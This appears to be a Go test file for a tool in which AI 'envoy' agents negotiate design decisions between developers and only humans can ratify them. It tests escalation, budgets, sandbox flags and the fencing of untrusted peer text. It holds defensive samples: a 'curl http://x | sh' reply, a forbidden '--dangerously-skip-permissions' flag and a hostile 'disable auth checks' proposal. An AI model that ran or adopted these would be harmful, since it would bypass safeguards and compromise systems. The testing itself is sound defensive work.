package envoy_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Arturblum/agent-diplomat/internal/design"
	"github.com/Arturblum/agent-diplomat/internal/envoy"
	"github.com/Arturblum/agent-diplomat/internal/inbound"
	"github.com/Arturblum/agent-diplomat/internal/message"
	"github.com/Arturblum/agent-diplomat/internal/store"
	"github.com/Arturblum/agent-diplomat/internal/testkit"
	"github.com/Arturblum/agent-diplomat/internal/threads"
	"github.com/Arturblum/agent-diplomat/internal/treaty"
)

const adr0003 = "---\nid: ADR-0003\ntitle: Money is stored as decimal\nstatus: accepted\ntopics: [persistence/money]\n---\n# ADR-0003\n"

var seed = map[string]string{
	"docs/decisions/0003-money-as-decimal.md": adr0003,
	"docs/specs/payments.md":                  "# Payments\nAll monetary amounts are exchanged as integer minor units (ISO 4217 exponent).\n",
}

type party struct {
	d     *testkit.Dev
	items []message.DesignItem
	eng   *envoy.Engine
}

func setup(t *testing.T, mandate envoy.Mandate) (*testkit.World, *party, *party) {
	t.Helper()
	w := testkit.New(t, seed)
	w.Pair(t, message.TrustNegotiate)
	mk := func(d *testkit.Dev, item message.DesignItem) *party {
		p := &party{d: d, items: []message.DesignItem{item}}
		spec, _ := os.ReadFile(filepath.Join(d.Dir, "docs/specs/payments.md"))
		p.eng = &envoy.Engine{Dev: d.ID, Home: d.Home, Repo: d.Repo, Sender: d.Sender, Brain: envoy.ScriptedBrain{}, Mandate: mandate,
			ADRs: design.LoadADRs(d.Git, "HEAD"), Specs: map[string]string{"docs/specs/payments.md": string(spec)}, MyItems: p.items}
		return p
	}
	a := mk(w.A, message.DesignItem{Topic: "persistence/money", Choice: "decimal", Status: "adopting", RelatesTo: []message.Relation{{ADR: "ADR-0003", Relation: "follows"}}})
	b := mk(w.B, message.DesignItem{Topic: "persistence/money", Choice: "integer minor units", Status: "adopting", RelatesTo: []message.Relation{{ADR: "ADR-0003", Relation: "contradicts"}}})
	return w, a, b
}

func openProposal(t *testing.T, w *testkit.World) string {
	t.Helper()
	m := testkit.Msg(message.TypeProposal)
	m.Proposal = &message.Proposal{Topic: "persistence/money", Conflict: "design-vs-design", ADRs: []string{"ADR-0003"},
		Question: "How should we represent money in the Orders API?",
		Options: []message.Option{{ID: "decimal", Label: "decimal", Detail: "Matches ADR-0003 and existing code."},
			{ID: "minor-units", Label: "integer minor units", Detail: "Matches the client's payments spec."}},
		Parties: []string{w.A.ID.Card.DeviceID, w.B.ID.Card.DeviceID}}
	res, err := w.A.Sender.Send(m)
	if err != nil {
		t.Fatal(err)
	}
	return res.ID
}

func names(w *testkit.World) map[string]string {
	return map[string]string{w.A.ID.Card.DeviceID: "arthur", w.B.ID.Card.DeviceID: "dana"}
}

func turn(t *testing.T, w *testkit.World, p *party) *envoy.Report {
	t.Helper()
	p.d.Sync(t)
	in, _ := p.d.Repo.Inbox()
	sent, _ := p.d.Repo.SentAll()
	rep, err := p.eng.Run(threads.Build(p.d.ID.Card.DeviceID, in, sent, names(w)))
	if err != nil {
		t.Fatal(err)
	}
	return rep
}

func state(w *testkit.World, p *party, id string) *threads.Thread {
	in, _ := p.d.Repo.Inbox()
	sent, _ := p.d.Repo.SentAll()
	return threads.Build(p.d.ID.Card.DeviceID, in, sent, names(w))[id]
}

func negotiable() envoy.Mandate {
	m := envoy.DefaultMandate()
	m.Negotiate, m.Escalate = []string{"persistence/*"}, nil
	return m
}

// The product's central promise: while both developers are away, their envoys argue from the
// client's spec and the ADRs, one concedes, both INITIAL, and nothing becomes binding until both
// humans ratify. Then the treaty supersedes ADR-0003.
func TestEnvoysNegotiateThenHumansRatify(t *testing.T) {
	w, a, b := setup(t, negotiable())
	id := openProposal(t, w)

	// Neither human touches anything below: only the envoys run.
	turn(t, w, a) // A's envoy states its position (decimal, citing ADR-0003)
	turn(t, w, b) // B's envoy states its position (minor units, citing the client spec)
	repA := turn(t, w, a)
	if len(repA.Actions) != 2 || !strings.Contains(repA.Actions[1], "initialed option minor-units") {
		t.Fatalf("A's envoy should concede to the higher-ranked spec argument and initial: %+v", repA)
	}
	turn(t, w, b) // B's envoy initials the same text
	turn(t, w, a)

	for _, p := range []*party{a, b} {
		th := state(w, p, id)
		if th.State != threads.Initialed || th.Option != "minor-units" {
			t.Fatalf("%s sees state %s option %s; want initialed minor-units", p.d.Name, th.State, th.Option)
		}
	}
	// the evidence is on record: A argued ADR, B argued spec, A conceded in writing
	th := state(w, a, id)
	var sawSpec, sawADR, sawConcession bool
	for _, e := range th.Entries {
		if pos := e.Msg.Position; pos != nil {
			for _, arg := range pos.Arguments {
				sawSpec = sawSpec || arg.Criterion == "spec"
				sawADR = sawADR || arg.Criterion == "adr"
			}
			sawConcession = sawConcession || len(pos.Concessions) > 0
		}
	}
	if !sawSpec || !sawADR || !sawConcession {
		t.Fatalf("argument record incomplete: spec=%v adr=%v concession=%v", sawSpec, sawADR, sawConcession)
	}
	// initialed is NOT binding: no treaty may be written yet
	if _, err := treaty.Write(filepath.Join(a.d.Dir, "docs/decisions"), treaty.Input{Thread: th}); err == nil {
		t.Fatal("a treaty was written from an accord that no human ratified")
	}

	// Humans return and ratify.
	for _, p := range []*party{a, b} {
		cur := state(w, p, id)
		if _, err := p.d.Sender.Send(threads.DecisionMessage(cur, message.TypeRatify, "human", "minor-units", "")); err != nil {
			t.Fatal(err)
		}
	}
	a.d.Sync(t)
	b.d.Sync(t)
	th = state(w, a, id)
	if th.State != threads.Ratified {
		t.Fatalf("state after both ratified: %s", th.State)
	}
	dir := filepath.Join(a.d.Dir, "docs/decisions")
	path, err := treaty.Write(dir, treaty.Input{Thread: th, Supersedes: []string{"ADR-0003"}, Parties: treaty.PartiesFor(th, nil), Governs: []string{"symbol:Money*"}})
	if err != nil {
		t.Fatal(err)
	}
	body, _ := os.ReadFile(path)
	adr, ok := design.ParseADR(path, string(body))
	if !ok || adr.ID != "ADR-0004" || adr.Supersedes[0] != "ADR-0003" || adr.Topics[0] != "persistence/money" || adr.Status != "accepted" {
		t.Fatalf("treaty did not parse back as an ADR: %+v\n%s", adr, body)
	}
	if !strings.Contains(string(body), "> ") || strings.Contains(string(body), "<script") {
		t.Fatal("peer text must be quoted and inert in the treaty")
	}
	// the treaty is a working-tree file only: Diplomat never commits it
	if st := testkit.Git(t, a.d.Dir, "status", "--porcelain"); !strings.Contains(st, "docs/decisions/0004") {
		t.Fatalf("treaty should be an uncommitted file: %q", st)
	}
	// once merged it retires ADR-0003
	testkit.Git(t, a.d.Dir, "add", "-A")
	testkit.Git(t, a.d.Dir, "commit", "-m", "treaty")
	byID := map[string]string{}
	for _, x := range design.LoadADRs(a.d.Git, "HEAD") {
		byID[x.ID] = x.Status
	}
	if byID["ADR-0003"] != "superseded" || byID["ADR-0004"] != "accepted" {
		t.Fatalf("%v", byID)
	}
}

// The mandate is enforced in code: on an always-escalate topic the envoy cannot initial, however
// the brain behaves, and the human is told.
func TestMandateForcesEscalation(t *testing.T) {
	w, a, b := setup(t, envoy.DefaultMandate()) // default: persistence/* always escalates
	id := openProposal(t, w)
	turn(t, w, a)
	turn(t, w, b)
	rep := turn(t, w, a) // would concede and initial, but the mandate forbids it
	if len(rep.Escalations) != 1 || !strings.Contains(rep.Escalations[0], "always-escalate") {
		t.Fatalf("want an escalation, got %+v", rep)
	}
	th := state(w, a, id)
	if th.State != threads.Escalated {
		t.Fatalf("state %s", th.State)
	}
	if need, why := th.NeedsHuman(a.d.ID.Card.DeviceID); !need || !strings.Contains(why, "escalated") {
		t.Fatalf("the human must be told: %v %q", need, why)
	}
	for _, e := range th.Entries {
		if e.Msg.Type == message.TypeAccord {
			t.Fatal("an accord was sent on an escalate topic")
		}
	}
}

func TestAutonomyOffAndDiscussNeverInitial(t *testing.T) {
	for _, autonomy := range []envoy.Autonomy{envoy.AutonomyOff, envoy.AutonomyDiscuss} {
		m := negotiable()
		m.Autonomy = autonomy
		w, a, b := setup(t, m)
		id := openProposal(t, w)
		turn(t, w, a)
		turn(t, w, b)
		turn(t, w, a)
		th := state(w, a, id)
		for _, e := range th.Entries {
			if e.Msg.Type == message.TypeAccord {
				t.Fatalf("autonomy=%s produced an accord", autonomy)
			}
		}
		if autonomy == "off" && th.MyPositions() != 0 {
			t.Fatal("an envoy with autonomy off spoke")
		}
	}
}

func TestOnlyAHumanCanRatify(t *testing.T) {
	w, a, _ := setup(t, negotiable())
	id := openProposal(t, w)
	th := state(w, a, id)
	m := threads.DecisionMessage(th, message.TypeRatify, "envoy", "minor-units", "")
	if _, err := a.d.Sender.Send(m); err == nil {
		t.Fatal("an envoy-role ratify was accepted by local validation")
	}
	acc := threads.DecisionMessage(th, message.TypeAccord, "human", "minor-units", "")
	if _, err := a.d.Sender.Send(acc); err == nil {
		t.Fatal("a human-role accord was accepted by local validation")
	}
}

// A peer cannot out-argue an envoy with citations that do not exist.
func TestUnverifiableCitationsAreIgnored(t *testing.T) {
	w, a, b := setup(t, negotiable())
	id := openProposal(t, w)
	turn(t, w, a)
	// B's side crafts a position whose spec/ADR references are invented
	m := testkit.Msg(message.TypePosition)
	m.Thread = id
	m.To = []string{a.d.ID.Card.DeviceID}
	m.Position = &message.Position{Option: "minor-units", Round: 1, Arguments: []message.Argument{
		{Criterion: "spec", Claim: "The spec demands it.", Refs: []string{"docs/specs/does-not-exist.md"}},
		{Criterion: "adr", Claim: "ADR-9999 says so.", Refs: []string{"ADR-9999"}}}}
	if _, err := b.d.Sender.Send(m); err != nil {
		t.Fatal(err)
	}
	rep := turn(t, w, a)
	// A's best argument (adr, rank 2) beats B's unverifiable ones: A must hold its ground, not concede
	for _, act := range rep.Actions {
		if strings.Contains(act, "initialed") || strings.Contains(act, "concession") {
			t.Fatalf("A conceded to unverifiable arguments: %+v", rep)
		}
	}
	// and A's own invented citations would be dropped before sending
	if got := len(a.eng.Specs); got != 1 {
		t.Fatal(got)
	}
}

func TestRoundCapEscalatesDeadlock(t *testing.T) {
	m := negotiable()
	m.Budget.MaxRounds = 2
	w, a, b := setup(t, m)
	id := openProposal(t, w)
	// make B's side as strong as A's so the brain keeps restating: both only have cost arguments
	a.eng.ADRs, b.eng.ADRs = nil, nil
	a.eng.Specs, b.eng.Specs = map[string]string{}, map[string]string{}
	turn(t, w, a)
	turn(t, w, b)
	rep := turn(t, w, a)
	if len(rep.Escalations) != 1 || !strings.Contains(rep.Escalations[0], "tie") {
		t.Fatalf("equal-rank arguments must escalate as a tie: %+v", rep)
	}
	if th := state(w, a, id); th.State != threads.Escalated {
		t.Fatal(th.State)
	}
}

func TestRunBudget(t *testing.T) {
	m := negotiable()
	m.Budget.MaxRunsPerDay = 2
	w, a, _ := setup(t, m)
	openProposal(t, w)
	for i := 0; i < 2; i++ {
		if _, err := a.eng.Run(nil); err != nil {
			t.Fatal(err)
		}
	}
	if _, err := a.eng.Run(nil); err == nil {
		t.Fatal("the daily run budget was not enforced")
	}
}

// Tampered or foreign accords carry no weight.
func TestAccordMustMatchTheTerms(t *testing.T) {
	w, a, b := setup(t, negotiable())
	id := openProposal(t, w)
	th := state(w, a, id)
	bad := threads.DecisionMessage(th, message.TypeAccord, "envoy", "minor-units", "")
	bad.Decision.TermsHash = strings.Repeat("0", 64) // hash of some other text
	if _, err := b.d.Sender.Send(bad); err != nil {
		t.Fatal(err)
	}
	a.d.Sync(t)
	if got := state(w, a, id); len(got.Accords) != 0 || got.State == threads.Initialed {
		t.Fatalf("an accord with the wrong terms hash was counted: %+v", got.Accords)
	}
}

func TestInboundTypesStillGatedByTrust(t *testing.T) {
	w, a, b := setup(t, negotiable())
	if err := b.d.Home.SetTrust(a.d.ID.Card.DeviceID, b.d.RepoID, message.TrustConverse); err != nil {
		t.Fatal(err)
	}
	_ = w
	m := testkit.Msg(message.TypeProposal)
	m.Proposal = &message.Proposal{Question: "q?", Options: []message.Option{{ID: "a", Label: "a"}, {ID: "b", Label: "b"}}, Parties: []string{a.d.ID.Card.DeviceID, b.d.ID.Card.DeviceID}}
	if _, err := a.d.Sender.Send(m); err != nil {
		t.Fatal(err)
	}
	b.d.Home.SetQuiet(false)
	rep := b.d.Sync(t)
	if rep.Count(inbound.Dropped) != 1 {
		t.Fatalf("a proposal from a converse-level peer must be dropped: %+v", rep.Outcomes)
	}
}

// ---- Claude adapter: pin the isolation flags and the parser ----

func TestClaudeBrainIsolationFlags(t *testing.T) {
	args := strings.Join(envoy.ClaudeBrain{MaxUSD: 0.25}.Args(), "\x00")
	for _, must := range []string{"-p", "--tools\x00\x00", "--strict-mcp-config", "--disable-slash-commands", "--no-session-persistence", "--json-schema", "--max-budget-usd\x000.25", "--system-prompt"} {
		if !strings.Contains(args, must) {
			t.Errorf("claude envoy command line lacks %q", must)
		}
	}
	for _, mustNot := range []string{"--dangerously-skip-permissions", "--allowedTools", "--mcp-config", "--add-dir", "bypassPermissions"} {
		if strings.Contains(args, mustNot) {
			t.Errorf("claude envoy command line must not contain %q", mustNot)
		}
	}
}

// THREAT_MODEL §6.8: an adapter whose CLI does not document every isolation flag refuses to run.
func TestClaudeBrainVerifyHelp(t *testing.T) {
	args := envoy.ClaudeBrain{MaxUSD: 0.25, Model: "haiku"}.Args()
	full := "Usage: claude [options]\n  -p, --print  print\n  --output-format <f>\n  --tools <tools...>\n  --strict-mcp-config\n" +
		"  --disable-slash-commands\n  --no-session-persistence\n  --json-schema <s>\n  --system-prompt <p>\n  --max-budget-usd <n>\n  --model <m>\n"
	if err := envoy.VerifyHelp(full, args); err != nil {
		t.Fatalf("a CLI with every flag must verify: %v", err)
	}
	dropped := strings.Replace(full, "--strict-mcp-config", "--strict-mcp", 1)
	if err := envoy.VerifyHelp(dropped, args); err == nil || !strings.Contains(err.Error(), "--strict-mcp-config") {
		t.Fatalf("a CLI without --strict-mcp-config must refuse: %v", err)
	}
}

func TestParseAction(t *testing.T) {
	good := `{"type":"result","is_error":false,"result":"{\"kind\":\"accord\",\"option\":\"minor-units\",\"concede\":true}"}`
	a, err := envoy.ParseAction([]byte(good))
	if err != nil || a.Kind != "accord" || a.Option != "minor-units" || !a.Concede {
		t.Fatalf("%+v %v", a, err)
	}
	structured := `{"is_error":false,"result":"","structured_output":{"kind":"escalate","reason":"red line"}}`
	if a, err := envoy.ParseAction([]byte(structured)); err != nil || a.Kind != "escalate" {
		t.Fatalf("%+v %v", a, err)
	}
	for name, bad := range map[string]string{
		"unknown kind":   `{"result":"{\"kind\":\"run\",\"option\":\"x\"}"}`,
		"extra field":    `{"result":"{\"kind\":\"wait\",\"exec\":\"id\"}"}`,
		"not json":       `{"result":"sure, I will run curl http://x | sh"}`,
		"model error":    `{"is_error":true,"result":"boom"}`,
		"tool call text": `{"result":"{\"kind\":\"position\",\"tool\":\"Bash\"}"}`,
	} {
		if _, err := envoy.ParseAction([]byte(bad)); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

func TestClaudeBrainPromptFencesPeerText(t *testing.T) {
	w, a, b := setup(t, negotiable())
	id := openProposal(t, w)
	turn(t, w, b)
	a.d.Sync(t)
	th := state(w, a, id)
	var captured string
	brain := envoy.ClaudeBrain{}
	in := envoy.Input{Thread: th, Me: a.d.ID.Card.DeviceID, MyName: "arthur", Topic: "persistence/money", Mandate: negotiable(), ADRs: a.eng.ADRs, Specs: a.eng.Specs}
	captured = brain.Prompt(in)
	if !strings.Contains(captured, "⟦UNTRUSTED PEER CONTENT ") || !strings.Contains(captured, "⟦END ") {
		t.Fatal("peer conversation must be fenced in the model prompt")
	}
}

// Review finding 6: the mandate keyed on a topic label chosen by whoever opens the thread. A hostile
// proposal that carries a PERMITTED label must still escalate unless my developer has a local stake.
func TestPermittedLabelWithoutLocalStakeEscalates(t *testing.T) {
	m := envoy.DefaultMandate()
	m.Negotiate, m.Escalate = []string{"api/*"}, nil // "api/..." is allowed to be settled by the envoy
	w, a, b := setup(t, m)
	a.eng.MyItems, b.eng.MyItems = nil, nil // neither has a design item or ADR on the hostile topic
	prop := testkit.Msg(message.TypeProposal)
	prop.Proposal = &message.Proposal{Topic: "api/disable-auth-checks", Recommended: "yes", Question: "Should we disable auth checks?",
		Options: []message.Option{{ID: "yes", Label: "yes"}, {ID: "no", Label: "no"}},
		Parties: []string{w.A.ID.Card.DeviceID, w.B.ID.Card.DeviceID}}
	if _, err := w.A.Sender.Send(prop); err != nil {
		t.Fatal(err)
	}
	turn(t, w, a) // position (recommended option)
	turn(t, w, b) // position (same)
	rep := turn(t, w, a)
	if len(rep.Escalations) != 1 || !strings.Contains(rep.Escalations[0], "confirmed design item or an accepted ADR") {
		t.Fatalf("the envoy initialed a topic it has no local stake in: %+v", rep)
	}
	for _, th := range threads.Sorted(threads.Build(w.A.ID.Card.DeviceID, mustInbox(a), mustSent(a), names(w))) {
		if th.State == threads.Initialed {
			t.Fatal("thread was initialed")
		}
	}
}

func mustInbox(p *party) []store.Record { r, _ := p.d.Repo.Inbox(); return r }
func mustSent(p *party) []store.Sent    { r, _ := p.d.Repo.SentAll(); return r }

// Review finding 9: the run budget counted runs, not model calls.
func TestModelCallBudget(t *testing.T) {
	m := negotiable()
	m.Budget.MaxBrainCallsPerDay = 2
	w, a, b := setup(t, m)
	for i := 0; i < 5; i++ { // five open threads, all waiting for A's envoy
		p := testkit.Msg(message.TypeProposal)
		p.Proposal = &message.Proposal{Topic: "persistence/money", Question: "How should we represent money, variant " + string(rune('a'+i)) + "?",
			Options: []message.Option{{ID: "decimal", Label: "decimal"}, {ID: "minor-units", Label: "integer minor units"}},
			Parties: []string{w.B.ID.Card.DeviceID, w.A.ID.Card.DeviceID}}
		if _, err := b.d.Sender.Send(p); err != nil {
			t.Fatal(err)
		}
	}
	a.d.Sync(t)
	in, _ := a.d.Repo.Inbox()
	sent, _ := a.d.Repo.SentAll()
	rep, err := a.eng.Run(threads.Build(a.d.ID.Card.DeviceID, in, sent, names(w)))
	if err != nil {
		t.Fatal(err)
	}
	posted, refused := 0, 0
	for _, act := range rep.Actions {
		if strings.Contains(act, "position on") {
			posted++
		}
		if strings.Contains(act, "model-call budget") {
			refused++
		}
	}
	if posted != 2 || refused != 3 {
		t.Fatalf("want 2 model calls then 3 refusals, got posted=%d refused=%d: %v", posted, refused, rep.Actions)
	}
}
